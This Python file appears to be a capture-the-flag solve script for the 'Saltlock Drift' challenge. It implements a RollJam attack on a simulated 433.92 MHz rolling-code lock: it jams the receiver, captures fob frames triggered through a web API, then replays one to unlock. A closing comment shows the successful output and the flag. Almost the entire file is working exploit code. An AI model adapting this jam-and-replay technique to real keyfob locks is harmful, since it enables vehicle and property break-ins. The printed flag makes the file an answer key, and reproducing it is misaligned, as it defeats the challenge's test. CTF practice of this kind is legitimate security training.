#!/usr/bin/env python3
# Saltlock Drift — HTB Cyber Apocalypse 2026 (The Salt Crown)
# RollJam against the simulated 433.92 MHz OOK rolling-code lock.
#
#   RF service (text): STATUS / JAM ON|OFF / TX <hex> / QUIT; mirrors keyfob TX as "RX ... raw=<hex>"
#   HMI web (JSON):    POST /api/fob {"button":"unlock"} emits a frame; GET /api/state has receiver_counter
#
# Attack: jam the receiver so its counter stalls, capture the fob's (now future)
# frames off-air, un-jam, then TX-replay one captured frame -> exploit_unlock -> flag.
#
# Set RF_HOST/RF_PORT (RF service) and HMI_HOST/HMI_PORT (web) for the spawned instance.
import socket, json, time, threading, re

RF_HOST, RF_PORT = "127.0.0.1", 0      # <-- RF-433 text service (STATUS/JAM/TX)
HMI_HOST, HMI_PORT = "127.0.0.1", 0    # <-- FrostlineHMI web (/api/fob, /api/state)


def http(host, port, method, path, body=None):
    s = socket.socket(); s.settimeout(10); s.connect((host, port))
    b = json.dumps(body) if body is not None else ""
    req = f"{method} {path} HTTP/1.1\r\nHost: x\r\nConnection: close\r\n"
    if method == "POST":
        req += f"Content-Length: {len(b)}\r\nContent-Type: application/json\r\n"
    s.sendall((req + "\r\n" + (b if method == "POST" else "")).encode())
    buf = b""
    while True:
        c = s.recv(65536)
        if not c:
            break
        buf += c
    return json.loads(buf.split(b"\r\n\r\n", 1)[1])


def main():
    rf = socket.socket(); rf.settimeout(1); rf.connect((RF_HOST, RF_PORT))
    captured, stop = [], False

    def reader():
        part = b""
        while not stop:
            try:
                c = rf.recv(4096)
                if not c:
                    break
                part += c
                while b"\n" in part:
                    ln, part = part.split(b"\n", 1)
                    s = ln.decode(errors="replace")
                    m = re.search(r"raw=([0-9A-Fa-f]+)", s)
                    if m and "RX" in s:
                        captured.append(m.group(1))
            except socket.timeout:
                pass
    threading.Thread(target=reader, daemon=True).start()

    def rf_send(x):
        rf.sendall((x + "\n").encode()); time.sleep(1.0)

    time.sleep(1.2)
    rf_send("JAM ON")                              # 1. deafen the receiver
    for _ in range(2):                             # 2. press while jammed -> bank future frames
        http(HMI_HOST, HMI_PORT, "POST", "/api/fob", {"button": "unlock"})
        time.sleep(1.5)
    rf_send("JAM OFF")                             # 3. un-jam
    if captured:
        rf_send("TX " + captured[0])               # 4. replay a banked (future, unused) frame
    time.sleep(1.5)
    rf_send("STATUS")
    time.sleep(1.5)
    stop = True

    st = http(HMI_HOST, HMI_PORT, "GET", "/api/state")
    print("state:", json.dumps(st))
    for ev in st.get("events", []):
        print("event:", ev)                        # the feeder/unlock event carries the flag


if __name__ == "__main__":
    main()

# -> CAR ACCEPT source=attacker result=exploit_unlock
#    HTB{r0llj4m_5alt_f0b_5pl1t_8f6740e78dc4d398d0290fc1474cbfe6}
